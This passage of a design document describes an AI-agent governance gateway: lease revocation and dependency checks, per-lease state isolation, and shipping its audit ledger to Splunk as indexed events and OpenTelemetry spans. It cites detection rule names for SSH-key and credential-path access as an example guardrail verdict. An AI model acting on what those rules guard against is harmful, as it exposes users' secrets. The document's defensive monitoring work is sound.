the log: a carried child, a re-admitted turn), withdrawn because what is in
force no longer grants it and nothing was admitted in its place
(`withdrawn:<id>`), as a subagent that answered (`subagent-end:<id>`, only on
a subagent's lease), with the end of a lease above it
(`cascade:<top>:<id>`, `top` an ancestor that has ended), or under a turn's
lease set aside for a later turn (`aside:<top>:<id>`, `top` an ancestor; its
own end is judged in turn). Only a turn's own lease ends with `turn-over:`,
so only its confirmed mail may still go out (`checkMailGrant`). Any other revoke
is a stop: `retire:<id>` (`scripts/revoke_lease.mjs`, an approver's stop, a
sibling dropped from the plan) and any other command id. So is an expiry
before the end, and a stop issued after a normal end, which is a command of
its own.

**Running calls.** While a gateway has a `run` or native Bash command running,
it asks each second which of their leases is stopped (`stoppedAmong`; the
broker's `lease.stopped`, which only reads, when the broker holds the ledger):
a lease, or a lease above it, that is `EXPIRED`, `ACTIVE` or `COMPLETING`
past its expiry, revoked by a stop, or ended by a withdrawal of its catalog
row (`axis.row.withdrawn`), also when its work ended first or the row was
restored since. It kills those commands, which end
`timed_out`; in the session sandbox only once the runner has killed their
processes (`request cancelled`), or as a refused `timeout` with
`executionUnknown` when the helper does not confirm that in 15 s. Any other lease that completed or ended as work ends is not stopped: its
command finishes within its timeout, and the lease's next check refuses.

**Dependencies.** When one lease receives another lease's output through a
handoff the gateway controls (a staging bring-up, §3.9.6; a seed from another
lease's copy or a carried child's handover, §3.9; a subagent's changes
delivered to its turn, §3.8: on its lease, and on the one under it whose files
they are), it first records that it depends on that lease,
as a `lease.depends` admission record in the authority log (§17), in the same
write transaction that checks the receiving lease is live, the source is a
lease of the same work, and the source's work still stands. Nothing is
recorded, and nothing of the source's is handed over, when any check fails.
An edge is recorded once per pair, never removed, and never on the lease
itself. A replacement lease records edges for its own files; edges are never
transferred.

Every broker check of a lease (admission, redeem, ticket, file grant, publish
grant for the publisher and the writer, pull request, terminal attach, and
staging release) walks the leases it and every lease above it depend on, the
leases above those, and what those depend on in turn, with a cycle ending the
walk. Each must be `ACTIVE` (and not past its deadline) or have ended as work
ends. The first one that was stopped refuses with `dependency_not_active`,
naming it as `dependency`. A lease whose work reaches more than 1024 leases
is refused with `dependency_limit`, which names none: ended leases stay in the
walk, because a stop of one still counts. A handoff that would pass that
limit is refused like one that cannot be recorded, and says so. A revoke of a lease never affects the leases it
depends on. A web fetch or search needs the turn's own lease to be in force,
but not the work that lease received to stand: a sibling that received none of
the stopped work keeps its `web` and `search` items, while the turn's own
grants nothing. An outside call (`axis.outside_call`) needs both. Once a lease is stopped, every lease that received its work is
refused from then on, and no later turn keeps it or takes it back. With
staging, the developer discards the staging that holds that work at the
session door, and the next message works from what was released (§3.9);
without it, an operator starts new work (`AXIS_NEW_WORK`).

**Owner.** A root's `principal_user`, `principal_tenant` and `principal_workspace`
are the session's identity at its mint. `principal_uid` and `principal_source`
are set only when the kernel named the user (`principal_source=kernel`, the
session door; `identity.uid` on the session's events); an asserted user leaves
both `NULL`. A child that names no user of its own inherits all three user
fields from its parent, so every lease under a door-started root carries the
uid. The authority log fixes all five (§17): a row whose owner was edited is
`state_mismatch`. The owner is enforced: a lease is resumed, completed or
minted under only by a session its owner admits (§3.3.3), else
`principal_mismatch`.

TTL, saga compensation, M3, evidence, and attestation are not D3. The two-tree
poster is D4 (`scripts/two_tree_poster.mjs`): a labelled replay file keys
`revoke` on one root; it is not a live DefenseClaw feed and does not prove
Cisco detection. Schema stays 1.2. It adds nothing to `evidence[]`.

```sql
-- D4-shaped walk: four snapshot fields, no clocks
SELECT lease_id, parent_lease_id, lease_epoch, state FROM leases;
```

---

## 13. State isolation (M1)

AXIS contains **this syscall**. D3 controls **whether this authority may
continue**. M1 isolates **whether leftover state is nameable** to another
lease root.

```
AXIS = can this syscall happen?
D3   = can this authority continue?
M1   = can this state be shared?
```

D3 ensures a drained root cannot continue acting. M1 ensures the effects and
state left behind by that root cannot silently become visible to an unrelated
root.

Default durable state is the lease workspace (`$AXIS_STATE_ROOT/<lease_id>/`,
sibling of `AUDIT_DB` unless `AXIS_STATE_ROOT` is set). The connector `run`
cwd is that directory, so AXIS `{workspace}` is lease-scoped. A sibling path
such as `../L-A/memory.db` is not nameable.

Cross-lease access exists only through a declared envelope. Audience must be a
subset of the writer's cone (writer + descendants on `parent_lease_id`). There
is no `audience=everyone`. L-A cannot declare share to sibling root L-B. A
child cannot share up to its parent. Gateway-mediated undeclared share is
`admission.decision=refuse`, `reason=cross_lease_state`,
`block_reason=cross_lease_state`. Envelope rows live on the same SQLite file
as leases and events; store down stays `audit_unavailable`, never a fake
refuse.

This increment does not parse `run` argv for paths (that would be a checker).
Halo `{tmpdir}` in the AXIS yaml remains shared — durable isolation is the
lease workspace. It adds nothing to `evidence[]`. Schema stays 1.2. Demo:
`scripts/state_isolation_demo.mjs`.

---

## 14. Splunk: a searchable copy of the ledger

Splunk is a copy the desk writes into, so it is not what proves the ledger was
not rewritten; the witness (§17) is. Splunk rows that match a witnessed
checkpoint are evidence of what the original rows said.

The SQLite ledger is the record. Splunk's main index (`SPLUNK_INDEX`, default
`axis`) holds a copy of it, written only by the ledger shipper below
through `shared/splunk_hec_sink.js` (the sink interface over Splunk's HTTP Event
Collector), so no command waits on Splunk. `scripts/audit_read.mjs` reads either
store with the same query.

- **As written.** The event is the HEC `event`, unchanged, with `prev_hash`
  when the ledger stamped it. The envelope adds only routing: `time` from the
  event, `source` = `ingest_source`, `host` = `identity.device_id`, and a
  sourcetype per family (`axis:toolcall`, `axis:session`, `axis:llm`,
  `axis:event`, and `axis:cc_hook` for the hook's events, §15).
- **What reaches Splunk.** The `events` rows (their `data`), and the authority
  log as its own stream (below). `device_samples`, `leases`,
  `authority_history`, and the other STATE tables stay in the ledger,
  as do the derived attribution columns (§10). `campaign_id` / `lease_id` still
  reach Splunk inside each `axis.toolcall` and `llm.request` `data`; per-call
  GPU use is `llm.request.gpu` (§9.2). Which further ledger data to index is
  the Splunk owner's choice.
- **Delivered means accepted.** `flush()` sends the queued events in batches.
  With a token that has indexer acknowledgement, an event counts as delivered
  once Splunk says it is indexed. Transient failures are retried; a refused
  token or index is final and turns `ok()` false.
- **Duplicates.** A batch resent after a lost acknowledgement can arrive
  twice: delivery is at-least-once, and readers deduplicate on `event_id`.
- **Reading.** `scripts/audit_read.mjs --store sqlite|splunk` answers the same
  filters (`--session`, `--trace`, `--event`, `--since`, `--limit`) with the
  same events from either store; `scripts/admission_demo.sh` checks that on
  real runs.

### The ledger's copy (`splunk/ship_ledger.mjs`)

`shared/ledger_shipper.js` sends the ledger's committed `events` rows through
the Splunk sink, each row's `data` as written, so the chain can be checked
against the ledger.

- **Catching up.** Rows go in `id` order after a watermark, the row id and
  `event_id` of the last row Splunk accepted, in `$AUDIT_DB.splunk-shipped`. It
  moves only after Splunk accepted a page (with `SPLUNK_HEC_ACK=1`, once indexed),
  so after an outage the next run resends from there. A ledger that no longer
  holds that event at that row was replaced and is refused.
- **Which layers.** `SPLUNK_SHIP_LAYERS` names the layers of the record to
  ship (§8.3), comma-separated from `work`, `authority`, `ledger`; `all`, the
  default, ships every row. With fewer, rows of the other layers, and rows of
  no layer, are left out whole, never in part: what is shipped is still each
  row as written, and the work rows' links name only work rows. Such a copy has
  gaps in its `prev_hash` chain where rows were left out, so only a copy of
  every layer can be checked against the witness (§17). The watermark records
  the layers (`<row id> <event_id> work,ledger`); a run with other layers is
  refused, as a copy must not hold some layers for only part of the ledger.
  Changing them means a new index, shipped from the start. A setting that names
  no layer is refused (exit 2).
- **The authority log.** With the authority layer (so by default), the
  shipper also sends `authority_log` (§17), the hash-chained record of each
  lease's mint, child mint, renew that moves the epoch, revoke and end, as its
  own stream: sourcetype `axis:authority_log`, source `authority_log`, one
  Splunk event a record with every column as stored (`seq`, `type`,
  `lease_id`, `parent_lease_id`, `epoch`, `state`, `spec_id`, `prev_hash`,
  `payload_sha256`, `payload` as its canonical JSON text, `record` in hex,
  `head`, `time`), so the copy's chain checks from the first record with
  `verifyAuthorityRows`. Its watermark, `$AUDIT_DB.splunk-shipped-authority-log`,
  is the `seq` and `head` of the last record Splunk accepted; a ledger whose
  record at that `seq` has another head, or that has no authority log under a
  watermark that says one was shipped, was replaced and is refused. Each page's
  chain is checked against the watermark before it is sent: a break (a record
  changed, removed or out of order) is refused with where it is, nothing from
  there is shipped, and the run exits 2. The two streams are shipped one after
  the other and neither holds back the other; at-least-once, deduplicate on
  `seq` and `head`.

### Spans for Splunk Agent Observability (`splunk/ship_otlp.mjs`)

`shared/otlp_shipper.js` sends the ledger's committed `events` rows to an
OTLP/HTTP trace receiver, Splunk Agent Observability or any other, as
OpenTelemetry spans in the GenAI conventions (`shared/otlp_spans.js`), encoded
as protobuf (`ExportTraceServiceRequest`, `application/x-protobuf`;
`shared/otlp_proto.js`, no package). Like the HEC copy, it only reads the
ledger, which stays the record.

- **Each row a span, with its own ids.** A row's `trace_id`, `span_id` and
  `links` (§8.2) are the span's. `llm.request` is
  `chat <model>` (kind `CLIENT`), from `time − result.duration_ms` to `time`,
  with its `gen_ai.*` attributes, but from no earlier than its turn's
  `llm.turn_classified`: `duration_ms` counts from when the harness's request
  came in, and the request went upstream only once the prompt was checked and
  the turn classified. `axis.toolcall` is
  `execute_tool <tool.name>`, with `gen_ai.tool.call.id` (the harness's
  `tool_use_id`) and the redacted argv as `gen_ai.tool.call.arguments`.
  `axis.outside_call`, `axis.fetch`, `axis.search` and `axis.subagent.start` are
  `execute_tool` too; `execute_tool delegate` lasts until the subagent's
  `axis.subagent.end`, and is sent with that row, as a span is sent once and
  sent at its start it would have no length. A delegate call whose subagent
  wrote no end is sent with the delegating session's first `axis.turn_end`,
  next `llm.turn_classified`, `llm.session_end` or `axis.session_end` after
  it, and lasts until that row; not with its next `llm.request`, as a harness
  can call its model while a subagent runs. The subagent's own spans can
  reach the receiver before it. Any other row is a workflow span named after its event,
  at its time, with `gen_ai.input.messages` `[GAS ledger row: <event>]` and
  `gen_ai.output.messages` `[the row as written is in gas.data]`.
- **Two span sets, `SPLUNK_AO_SPANS`.** Agent Observability documents agent,
  LLM, tool, retriever and workflow spans and what each must hold. `genai`, the
  default, sends the agent, model-call and tool spans, what it asks for, and
  the authority layer's control spans, and counts the rest (`others`). `all`
  sends every traced row: results, turn ends and sessions as workflow spans
  besides. Any other value is
  refused (exit 2). The watermark names the set beside the layers
  (`<layers>/<spans>`, e.g. `all/genai`), and a run with the other set is
  refused, as one with other layers is. Every span carries `gen_ai.conversation.id` and `gas.session` (the
  session), `gas.event`, `gas.event_id`, `gas.ledger.row`, `gas.layer`, the
  lease and root lease, and the row as written in `gas.data`. The resource is
  the row's `resource`, with `splunk_ao.session.id`.
- **The turn's root.** Every row of a turn is under the turn's `root_span_id`,
  which no row holds, so the shipper makes that span, `invoke_agent`, from the
  turn's `llm.turn_classified` (its id, start and prompt; it starts
  `classify_ms` before that row, where the classification and the prompt's
  check beside it began) and sends it with the
  row that closes the turn: the first `llm.request` of the trace that GAS
  refused, or that was allowed, answered 2xx and asked for no tool, else the
  turn's `axis.turn_end`. It ends at that row, with that call's answer (from
  `axis.turn_end`, the trace's last answer), and `gas.turn.closed_by_row`
  names the row. A refused call makes the output `[refused by GAS: <reason>]`
  and the span an error with that `error.type`, so a blocked prompt's turn is
  sent at once. An upstream failure does not close the turn, as the harness
  may retry it, nor does a call the model refused (`stop_reason` `refusal`,
  its provider's safety classifier), which the harness retries or answers
  with a new prompt: that call's `chat` span is an error, `error.type`
  `model_refusal`, its output `[refused by the model: …]` and any partial
  text, and a turn whose last answer was such a refusal ends saying so. So a turn is sent once, as soon as it has its outcome, and a
  shipper following the ledger never sends a root without one, but with live
  turns (below). `llm.turn_classified` is itself a
  workflow span under the root. A turn nothing closed by the time the
  session's next `llm.turn_classified` or its `llm.session_end` is written
  (the harness resent a refused prompt as a new turn on the same lease, so no
  `axis.turn_end` came; or it was the session's last) ends at that row, which
  `gas.turn.closed_by_row` names, with the trace's last answer; a closer of
  that trace written after it does not send the root again. A turn with no
  `llm.turn_classified` (the two-process connector) has no root span.
- **Live turns, `SPLUNK_AO_LIVE_TURNS=1`.** Agent Observability takes a trace
  that comes over OTLP as complete, and keeps the first input, output and name
  it gets for a span (a resent span changes only its times), so a root sent
  before its turn's answer would never get one. Its REST API can open a trace
  that is not complete and give it its answer later, and a trace opened so
  takes the turn's OTLP spans as they come (`shared/splunk_ao_live.js`). The
  row the turn's agent is named by opens it: its `llm.turn_classified` when the
  session's harness is named by then, else its first model call from the one
  that named it (a session's first turn). Before that row's page is sent, the
  shipper opens the trace (`POST /v2/projects/<id>/traces`, `is_complete`
  false, its id the OTLP trace id with the UUID version and variant digits
  set, as Agent Observability makes it, the root's name and prompt, the
  conversation as `session_external_id`, `reliable` true), waits until the
  trace can be read back (up to 30 s; spans that reach Agent Observability
  first make the trace themselves, complete), and sends the root in the page
  with its prompt and no output. Before the page with the row that closes the
  turn, the shipper finds the root in the trace by its OTLP span id
  (`external_id`, waiting up to 30 s for it to be ingested), gives it its
  answer and duration (`PATCH …/spans/<id>`), then the trace (`PATCH
  …/traces/<id>`, `is_complete` true); the page then sends the root again, for
  its end. The order matters: the resent root can complete the trace, and a
  complete trace takes no answer. A turn that ended in an error (GAS refused
  it) is given `status_code` 500 with its answer, which holds the reason: an
  update takes no attributes. A subagent's turn, in its delegating turn's
  trace, is sent as it opens and given its answer as it closes, and neither
  opens nor closes the trace. A turn that ends while its subagents still run
  is given its answer then, and its trace is closed, and its root sent again,
  at the row by which they are all done (`axis.subagent.end`, or the end of
  their session), or at the end of its own session. A turn that ends in the
  page it opens in, by a row that closes it or by its session's next turn or
  end, is sent as without live turns. A trace opened again (a resent page) is
  left as it is (error 2003), and a close finds a complete or missing trace
  (one sent over OTLP only) and leaves it alone.
  The live view holds up nothing else. Its REST calls are retried as the
  receiver's are (network errors, timeouts, 5xx and 429, 3 times). A turn that
  cannot be opened is logged and sent with its answer when it ends, and so are
  its subagents' turns; a close that fails, or finds the trace of a turn it
  opened complete, is logged, and the page is sent. After a call that failed
  every try, no turn is opened for a minute, or until a call is answered.
  Live turns
  need `SPLUNK_AO_CONSOLE_URL` and `SPLUNK_AO_API_KEY_FILE`, and are refused
  through a collector, which holds the key. They are off by default, as
  Agent Observability can complete an open trace before its turn closes (it
  does not document when; on Halo a trace left idle stayed open for 3
  minutes, and one with a subagent running was completed early): a top turn's
  answer still lands, from its resent root, but a subagent's turn in that trace
  can be left without its answer.
- **A model call names the model the gateway asked the provider for.** The
  gateway may send another model than the harness asked for (a forced
  frontier model, the router's pick), so `gen_ai.request.model` is the
  request's `model` as sent upstream, `gas.harness.requested_model` what the
  harness asked for, and `gas.model.replaced` true when the two differ. The
  span is `chat <gen_ai.response.model>`, else `chat <gen_ai.request.model>`.
- **Every span of a turn under its root.** The ledger's parents are causal: a
  tool call is under the `llm.request` that asked for it, and its
  `llm.ingress` under the call (§8.2). Splunk Agent Observability gives a model
  call's span no children, and the GenAI conventions put `chat` and
  `execute_tool` side by side under `invoke_agent`, so every span of a turn is
  sent as a child of the turn's root, the `parent_span_id` of its
  `llm.turn_classified`, or of its first `llm.request` when it has none. A
  row's `parent_span_id`, where it is not that root, is kept as the span's
  first link, with `gas.link.type` `caused_by`. A trace with neither row (a
  session's own trace) keeps the parents as written. The one exception is a
  tool call GAS checked: its `execute_tool` goes under the check that
  admitted it, which takes its place (below).
- **The agent, and what it delegated.** Splunk Agent Observability lists
  agents by `gen_ai.agent.name` on `invoke_agent`, and asks for the span to
  be named `invoke_agent <gen_ai.agent.name>`. The name is the harness of the
  session's model calls (`harness.release.harness` of its first
  `llm.request`, else `harness.client`), e.g. `claude-code`, and
  `gen_ai.agent.id` is the session; the turn's root, its `chat` and its
  `execute_tool` spans carry both, and the root `gen_ai.agent.version`. Other
  spans do not: a span with no GenAI operation and an agent name is typed an
  agent. A session that made no model call through GAS (an MCP host only
  runs tools) is named for the harness its rows name (`harness.client`),
  until a model call names it. A session whose harness is not named yet
  keeps `invoke_agent`. The shipper looks a session's name up by its
  campaign, an indexed column, and remembers one a model call gave; any
  other it looks up again on its next page of rows, not for each span. A
  subagent (a session an `axis.subagent.start` row names in
  `subagent.session`) is `<name> subagent`, and its spans are sent in the
  trace of the turn that delegated it: the receiver nests spans by parent
  and does not draw a link, so a `delegated_by` link alone would leave it a
  trace of its own. What has no parent there (its turns' roots, its
  session's rows) goes under the `execute_tool delegate` span that started
  it, so the trace keeps one span with no parent. That trace is the one the
  delegate span is sent in: `axis.subagent.start` is written in the
  delegating session's own trace, and goes under the turn it happened in
  like any tool row. Its spans keep
  `gas.session`, the trace the ledger gave them in `gas.trace.written`, and
  name `gas.agent.parent_session` and `gas.agent.depth`; their links follow
  their traces, and `gen_ai.conversation.id` and `splunk_ao.session.id` are
  the delegating session's, so the whole work is one session. A desk whose
  shipper is upgraded to this while a subagent runs splits that subagent's
  trace: what the old shipper sent stays in the subagent's own trace, without
  its turn's root, and the rest goes into the delegating turn's.
- **The calls a model call asked for.** `gen_ai.output.messages` of a model
  call names the calls in its `result.tool_use_ids`:
  `{"role":"assistant","content":"[withheld by GAS: …]","tool_calls":[{"id":"toolu_01","type":"function","function":{"name":"run","arguments":"[withheld by GAS: the arguments]"}}]}`,
  the tool taken from the ledger's call row with that id, `unknown` when that
  row is not in the ledger yet.
- **Content, only when the desk asks.** By default the ledger holds no
  prompt, completion or tool output (§6), and the receiver requires input and
  output attributes, so these say what was withheld: `gen_ai.input.messages`
  `[{"role":"user","content":"[withheld by GAS: 2 messages, 148 chars]"}]`,
  `gen_ai.output.messages` the completion's size, `gen_ai.tool.call.result`
  the outcome and exit code. With `GAS_LEDGER_CONTENT=on` on the gateway
  (`gateway/ledger_content.js`), rows written from then on hold the text under
  `content`, each piece `{text, chars, truncated?}`, redacted as argv is and
  then cut to `GAS_LEDGER_CONTENT_MAX_CHARS` (16384): `llm.request`
  `content.input` (the last message the request sent: the prompt, or the tool
  results of a continuation) and `content.output` (the completion's text),
  `llm.turn_classified` `content.prompt` (the user's words the turn was
  classified on), `axis.toolcall` `content.stdout` and `content.stderr`. The
  spans then carry that text: a model call's input and answer, the turn's
  prompt and answer, a tool's output and exit code. The HEC copy sends the rows as written, `content` with them.
- **Control spans.** A row of the authority layer (§8.3) is sent as
  `policy <event>`, `gas.span.type` `control`, with `gas.policy.event`,
  `gas.policy.decision`, `gas.policy.reason`, `gas.policy.lease_id` and
  `gas.policy.approver` (each where the row has one), and the same attributes
  as one span event named `gas.policy`. The kinds whose fields name no
  decision get one and a line saying what happened, `gas.policy.summary`,
  which is also the span's output: a receipt, harness or service
  `redeemed` (its command, lease, epoch and policy digest), a ticket `good`
  or `refused`, a terminal `attached` or `detached`, the policy probe and the
  catalog `admitted` (the roles, how many minted, and the rows held), an
  approval `pending` (its kind, row and envelope) and decided (its outcome,
  approver and wait; a decided row with `latency_ms` is the span
  `approval wait <kind>`, `turn` for a held turn, which starts `latency_ms`
  before the decision, so the trace shows how long what it held waited, with
  `gas.approval.wait_ns` and `gas.approval.id`), an authority
  claim `not_honoured` (its reason and what ran instead) and a turn `ended`
  (its reason and the leases revoked). Any other row's output is its decision
  and reason, else `[the row as written is in gas.data]`. A row of it that names only a lease
  gets ids made from the row: the trace from its `campaign_id` (else
  `lease_id`, else session), the span from its `event_id` (else its
  `  prev_hash`: the broker's rows have none), so it is sent again as the same
  span.
- **Who decided a tool call, under which policy.** An `execute_tool` span
  whose row has an `admission` carries GAS's decision, `gas.admission.decision`,
  `gas.admission.reason` and `gas.admission.policy_digest`; what it ran under,
  `gas.lease.envelope`, `gas.authority.label` and `gas.authority.row` (the
  catalog row the call claimed, absent when it ran on the turn's lease,
  whose row the turn's `axis.catalog.admit` names) and
  `gas.authority.route`; the AXIS policy in force, `gas.axis.policy_digest`
  (the envelope's policy file, whose kernel enforcement is what refuses a
  path), `gas.axis.enforced`, `gas.axis.degraded` (why a run AXIS made did
  not count as enforced: the markers the sandbox found in its output, kept
  on the row as `axis_degraded` when there are any, with AXIS's own lines
  behind them, such as the path Landlock skipped, as `axis_degraded_lines`
  and `gas.axis.degraded_lines`) and
  `gas.sandbox.backend`; and each policy
  engine's verdict, `defenseclaw.*` and `amd_rules.*`: `verdict`, `reason`,
  `severity`, `rule_ids`, `reachable`, `policy_digest`, `version`,
  `evaluation_id`. `gas.decision.summary`, also the span event `gas.decision`,
  says it in a line: "GAS admitted it under ReadOnly, the turn's lease;
  DefenseClaw 1.0.12 admitted; AMD rules amd-deskside-default@1
  admitted; AXIS enforced policy e22d2c0278ce in firecracker". What it says
  of AXIS is what `gas.axis.decision` says: `enforced policy …`,
  `enforcement unknown for policy …`, or `did not enforce policy …` for a run
  `not_enforced` or `degraded` (then with its markers), so only an enforced
  run reads as contained. The turn's
  root carries what DefenseClaw said of the prompt, from the
  `llm.turn_classified` row's `consult`: `defenseclaw.prompt.checked` (false
  with `DEFENSECLAW_CONSULT` off, the default), and when checked
  `defenseclaw.prompt.class`, `verdict`, `severity`, `rule_ids` and
  `policy_digest`; and `gas.turn.selector`, which selector classified the
  turn.
- **Each policy check is a control span.** No row holds them; the shipper
  makes them from the row that recorded the verdicts, with ids from that
  row's span, so a resent row makes the same spans. The checks are named and
  labelled as the OpenTelemetry GenAI draft for guardrails names them
  (semantic-conventions #3233): `apply_guardrail <guardian> <target>`, with
  `gen_ai.operation.name` `apply_guardrail`, `gen_ai.guardian.name` and
  `version`, `gen_ai.security.target.type` (`tool_call` or `llm_input`),
  `gen_ai.security.decision.type` (`allow` or `deny`; the draft has no hold,
  so a hold is `deny` and `gas.policy.decision` says `require_approval`),
  `gen_ai.security.decision.reason` when not allowed (for the combined
  verdict, GAS's reason and the rules of the engines it took, such as
  `policy: PATH-SSH-KEY, AMD-CRED-PATH`), and
  `gen_ai.security.policy.id`, the policy digest. A check's input is what it
  judged: the command, or the turn's prompt (withheld without
  `GAS_LEDGER_CONTENT`). A check with nothing under it, an engine's, is also
  a Splunk Agent Observability control
  span, with the attributes its SDK's `ControlSpan` writes:
  `galileo.span.kind` `control`, `gen_ai.operation.name` `control` (in place
  of `apply_guardrail`), and `agent_control.control_name` and
  `evaluator_name` (the engine), `check_stage` `pre`, `applies_to`
  (`tool_call`, or `trace_call` for the prompt), `action` (`deny` for a
  refusal or hold, else `observe`), `matched` and `error_message` (an engine
  that gave no verdict). Splunk shows a control span's output as its
  `agent_control` action and match and does not show its input, so what a
  check judged is also `gas.policy.checked`. Splunk's own Control filters on
  the Spans tab (Control Name, Action, Evaluator, …) fail with `Invalid filter
  name: 'control.name'` (error 1029), as its UI asks for fields its search
  does not have, and Control Id matches nothing, as no GAS check is an Agent
  Control definition; find them by Name (`defenseclaw`, `amd-rules`), the
  Type column (`control`) or, in a trace, Type: Control. Splunk allows no span under a control span, so a
  check with spans under it is `workflow`. A spans tree reads in the order
  things happened, so a tool call GAS checked is decided first and run after:
  `apply_guardrail gas tool_call`, the combined verdict
  (`gas.policy.decision`, `gas.policy.decided_by`, the engines whose verdict
  it took, and `gas.policy.approval_id` and `gas.policy.approver` for a run
  approved after a hold), is where the call's `execute_tool` would be, under
  the turn's root, with `apply_guardrail defenseclaw tool_call` and
  `apply_guardrail amd-rules tool_call`
  under it, one per `admission.engine.engines[]` entry (an admission from a
  single engine has that one engine under it), and then the call's
  `execute_tool` under it too, the run itself. There is no separate span for
  the run in the sandbox (there was, `sandbox run`, under `execute_tool`; a
  saved search on that name finds only spans sent before): the
  `execute_tool` of a command that ran carries
  what AXIS did with its policy as `gas.axis.decision`: `enforced`,
  `degraded` (with `gas.axis.degraded` and `gas.axis.degraded_lines`),
  `not_enforced` or `unknown`, with `gas.axis.mode`, `gas.run.exit` and
  `gas.run.outcome`. A call refused or held is still an `execute_tool` under
  its admission, with no length, at the row's time, and an error. Under the turn's
  root: `apply_guardrail defenseclaw llm_input`, when DefenseClaw checked the prompt
  (`llm.turn_classified` has a `consult`), with `gas.policy.class`. Each has
  `gas.span.type` `control`, `gas.policy.engine`, `gas.policy.stage`
  (`prompt` or `command`), `gas.policy.decision`, and, for an engine,
  `gas.policy.reason`, `severity`, `rule_ids`, `reachable`, `policy_digest`,
  `version`, `evaluation_id` (which joins DefenseClaw's own record) and
  `latency_ns`, and `gas.policy.summary` as its output. Durations on spans
  are in nanoseconds, as Splunk Agent Observability reads them. A refusal is a
  decision, not an error; only an engine that gave no verdict is an error,
  `engine_unreachable`. No row has these spans' times, so they are rebuilt and
  say so, `gas.timing` `reconstructed`: a run ends at its row's time and lasts
  `result.duration_ms`; admission ends where the run starts (at the row's time
  when nothing ran) and lasts the engine's `latency_ms`, its engines side by
  side from its start, each for its own; the prompt check starts
  `classify_ms` before its row's time (`llm.turn_classified.classify_ms`, from
  the start of the check to the classification) and lasts its `latency_ms`.
  Where the numbers do not fit, an engine slower than the admission that
  waited for it, a check slower than the classification, a latency missing,
  or a run approved after a hold (whose verdicts date from before it), the
  spans have no length, at the start of the run, with
  `gas.timing` `unavailable` and `gas.timing.why`; their latencies stay as
  attributes. Admission keeps its own length, so the `execute_tool` under it
  starts where it ends; `execute_tool` is the run alone, and carries
  `gas.run.duration_ns`, `gas.admission.duration_ns` and
  `gas.admission.timing`.
- **Each row in its turn.** A trace is one turn, with one root, and the turns
  of the subagents it delegated to, each under the delegate call that started
  it (above). A tool call or
  authority row written with no parent outside a turn's trace (on the
  session's trace, such as a refused `axis.fetch`, or with ids made from its
  campaign, such as `axis.catalog.admit`) is sent in the turn it happened in,
  under that turn's root, with `gas.trace.written` the trace it was written
  on: the turn the approval names (`approval.session` and `approval.turn`)
  for an `axis.approval.*` row, as it can be decided during a later turn;
  otherwise the session's (`identity.session`) latest `llm.turn_classified`
  before it. A row with neither stays where it was written. Housekeeping rows
  record the machinery working as it should, not a decision about the
  agent's work, and are workflow spans, sent only with the span set `all`:
  `axis.policy_probe.admitted`, `axis.receipt.redeemed`,
  `axis.harness.redeemed`, `axis.service.redeemed`, `axis.terminal.attach`
  and `detach`, an `axis.ticket.checked` that is `ok`, and an
  `axis.lineage.authority_mismatch` whose reason is `omitted`.
- **Refusals are errors.** A model call the gateway refused, or one the
  upstream failed (`decision: unknown`, HTTP 400 or more, 502 when it was
  unreachable), a blocked tool call (`decision: block`) or one that did not end
  `ok` has status `ERROR` and `error.type`: the refusal reason, the HTTP
  status, the block reason or the outcome.
- **Rows with no trace.** Any other row without a `trace_id` and `span_id` is
  no span; the run counts them.
- **Catching up.** Rows go in `id` order after a watermark of their own,
  `<row id> <event_id> <layers>/<spans>` in `$AUDIT_DB.splunk-ao-shipped`, which
  moves only after the receiver accepted a page. A ledger that no longer holds
  that event at that row is refused. `SPLUNK_AO_LAYERS` leaves rows of other
  layers out whole, and a run with other layers than the watermark names is
  refused. Network errors, timeouts, 5xx and 429 are retried; any other status
  leaves the page unshipped (exit 1). Spans the receiver accepts the page of
  and still rejects (`partialSuccess.rejectedSpans`) are counted and reported
  (exit 1), not resent.
- **Where.** `SPLUNK_AO_OTLP_URL` as given; else `SPLUNK_AO_CONSOLE_URL` +
  `/otel/v1/traces` (a standalone or on-premises deployment); else
  `SPLUNK_AO_REALM`'s `https://ingest.<realm>.observability.splunkcloud.com/v2/trace/otlp`.
  The key from a file: `SPLUNK_AO_API_KEY_FILE` (header `Splunk-AO-API-Key`)
  or `SPLUNK_AO_O11Y_TOKEN_FILE` (`X-SF-Token`). `SPLUNK_AO_PROJECT` and
  `SPLUNK_AO_AGENT_STREAM` go as `project` and `logstream`, the headers Agent
  Observability routes by.
- **Through the Splunk OpenTelemetry Collector.** `platforms/halo/install_collector.sh`
  runs the collector on `127.0.0.1` and the service `gas-ship-otlp`, which
  runs `ship_otlp.mjs --follow` as `gas-broker` with
  `SPLUNK_AO_VIA_COLLECTOR=1` and `SPLUNK_AO_OTLP_URL` on this host. It sends
  each commit as it lands: it watches the ledger's directory for a change to
  the ledger or its write-ahead log, waits 250 ms for the writes to settle,
  and ships from the watermark; with no change for 30 s it ships anyway, and a
  failed run is retried after 1 s, doubling up to 30 s. Its binary is kept outside `/opt/gas`, which a desk upgrade
  replaces. The collector holds the key and adds the headers above itself;
  the shipper needs none of them, and refuses a collector URL off this host.
  The collector is configured to pass each request through (no queue, no
  batching, no retry of its own), so its receiver answers only once Splunk
  has, and the watermark moves only for spans Splunk took. With its default
  queue it acknowledges what it has only queued: on Halo (its HEC receiver,
  Splunk down, the collector restarted), all 7,896 queued events were gone
  while the shipper's watermark said sent. Spans Splunk accepts and still rejects are logged by the
  collector, not reported back to the shipper.
- **The HEC copy, when asked.** `install_collector.sh` with
  `GAS_SPLUNK_HEC=collector` sends the HEC copy through the same collector
  (`direct`: straight to Splunk; `off`, the default: none). `ship_ledger.mjs`
  then runs with `SPLUNK_HEC_VIA_COLLECTOR=1` and sends each row's `data` as a
  JSON string rather than an object: the collector's `splunk_hec` receiver
  decodes an object and its exporter writes it out with the keys re-sorted
  (on Halo, all 8,146 envelopes), but passes a string through, so Splunk still
  holds the rows as written (on Halo, all 7,896 events and authority records,
  byte-identical, sourcetype, index, source and host as sent; the envelope
  `time` re-written within a microsecond in 472). Passed through as above,
  the collector answers only after Splunk has: with Splunk answering 503 the
  shipper moved no watermark, and with the collector killed mid-run it had
  claimed only what Splunk took, so the next run lost nothing (250 events
  arrived twice). Its HEC exporter has no indexer acknowledgement, so through
  the collector a row counts as shipped once Splunk answered 200; direct, with
  `SPLUNK_HEC_ACK=1`, once Splunk indexed it.

## 15. The Claude Code hook stream (`claude_code.pretooluse`)

With `CLAUDE_HOOK=log`, the optional hook (`claude_code_hook/`) writes one event
per `mcp__axis__run` call to a local spool and to the hook index
